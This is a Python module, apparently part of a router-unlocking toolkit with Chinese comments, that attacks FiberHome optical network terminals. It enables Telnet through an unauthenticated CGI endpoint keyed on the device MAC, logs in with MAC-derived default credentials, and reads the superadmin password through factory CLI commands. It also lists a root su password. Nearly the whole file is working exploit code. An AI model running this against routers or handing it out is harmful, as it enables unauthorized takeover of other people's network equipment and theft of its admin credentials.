# -*- coding: utf-8 -*-
"""烽火（FiberHome）光猫：开启 Telnet 并读取超级管理员密码。

适用：HG6042A1 / HG6543C1 / HG6145D1 等烽火 ONT（移动定制居多）。

流程：
  1. 用设备 MAC 开启 Telnet：
       http://<ip>/cgi-bin/telnetenable.cgi?telnetenable=1&key=<MAC>
     注意两点：
       * 页面里的 `if( '1' == '1' )` 才是结果，HTTP 200 不代表成功，失败同样回 200。
       * 不同型号/固件监听端口不一样：老机型在 8080，HG6145D1 在 80，两个都试。
       * key 可能是标签上的 MAC，也可能是它的 +N（br0 / LAN 口 MAC 常是 +1），都试。
  2. Telnet 登录：admin / Fh@<MAC 后六位大写>
  3. 进入命令行后：
        load_cli factory
        show admin_name
        show admin_pwd
  4. 若需 su：root / hg2x0（部分固件）
"""
import re

from .core import Http, Telnet, log

# telnetenable.cgi 的结果标记：if( '1' == '1' ) 为开启成功，'0' 为失败
_RESULT_RE = re.compile(r"if\(\s*'([01])'\s*==\s*'1'\s*\)")


def _offset_mac(mac, delta):
    """在 MAC 最后一个字节上做偏移，得到同设备相邻接口的 MAC。"""
    value = (int(mac[-2:], 16) + delta) % 256
    return mac[:-2] + "%02X" % value


class FiberHome:
    def __init__(self, ip, port=8080, timeout=8):
        self.ip = ip
        self.port = port
        self.timeout = timeout
        self.http = Http("http://%s:%d" % (ip, port), timeout)

    @staticmethod
    def normalize_mac(mac):
        """接受 AA:BB:CC:DD:EE:FF / aa-bb-... / 无分隔，统一成大写 12 位。"""
        hexonly = re.sub(r"[^0-9A-Fa-f]", "", mac)
        if len(hexonly) != 12:
            raise ValueError("MAC 需要 12 位十六进制，收到 %r" % mac)
        return hexonly.upper()

    @staticmethod
    def default_password(mac):
        return "Fh@" + FiberHome.normalize_mac(mac)[-6:]

    def _http(self, port):
        if port == self.port:
            return self.http
        return Http("http://%s:%d" % (self.ip, port), self.timeout)

    def _enable_on(self, port, key):
        url = "/cgi-bin/telnetenable.cgi?telnetenable=1&key=%s" % key
        try:
            body, st = self._http(port).get(url)
        except Exception as e:
            log("WARN", ":%d telnetenable.cgi 请求失败: %s" % (port, e))
            return False
        m = _RESULT_RE.search(body or "")
        ok = bool(m) and m.group(1) == "1"
        log("HTTP", ":%d %s → %d %s" % (port, url, st, "开启成功" if ok else "未开启"))
        return ok

    def enable_telnet(self, mac, ports=None):
        """尝试开 Telnet，返回 (port, key)；全部失败返回 None。

        候选顺序：标签 MAC → +1（br0 / LAN 口，最常见） → -1，
        每个候选都试一遍 80 与 8080，命中即停。
        """
        base = self.normalize_mac(mac)
        keys = [base]
        for delta in (1, -1):
            v = _offset_mac(base, delta)
            if v not in keys:
                keys.append(v)
        ports = ports or [self.port] + [p for p in (80, 8080) if p != self.port]
        for key in keys:
            for port in ports:
                if self._enable_on(port, key):
                    log("DATA", "Telnet 已开启  port=%d  key=%s" % (port, key))
                    return port, key
        log("WARN", "telnetenable.cgi 在所有候选 MAC / 端口上均未成功")
        return None

    def login(self, key):
        user = "admin"
        passwords = []
        for cand in (key, _offset_mac(key, -1)):
            pw = "Fh@" + cand[-6:]
            if pw not in passwords:
                passwords.append(pw)
        for pw in passwords:
            tn = Telnet(self.ip, 23)
            if tn.login(user, [pw]):
                log("AUTH", "Telnet %s / %s 登录成功" % (user, pw))
                return tn
            tn.close()
            log("WARN", "Telnet 默认凭据被拒（%s / %s）" % (user, pw))
        return None

    def read_super_password(self, tn):
        """load_cli factory 后读取超管账号密码。"""
        tn.send("load_cli factory")
        tn.read_for(1.5)
        name = self._query(tn, "show admin_name")
        pwd = self._query(tn, "show admin_pwd")
        if pwd:
            log("DATA", "超管账号 %s / %s" % (name or "telecomadmin", pwd))
        else:
            log("WARN", "未能读取 admin_pwd，可能固件不支持 factory 模式")
        return name, pwd

    @staticmethod
    def _query(tn, cmd):
        tn.send(cmd)
        out = tn.read_for(1.5)
        # 取最后一行非提示符内容
        for line in reversed(out.splitlines()):
            s = line.strip()
            if not s or s.endswith("#") or s.endswith(">") or cmd in s:
                continue
            m = re.search(r"[:=]\s*(\S+)", s)
            return (m.group(1) if m else s)
        return ""

    def run(self, mac):
        log("INFO", "烽火流程  目标 %s:%d  MAC=%s" % (self.ip, self.port, mac))
        got = self.enable_telnet(mac)
        key = got[1] if got else self.normalize_mac(mac)
        tn = self.login(key)
        if not tn:
            return None
        try:
            return self.read_super_password(tn)
        finally:
            tn.close()
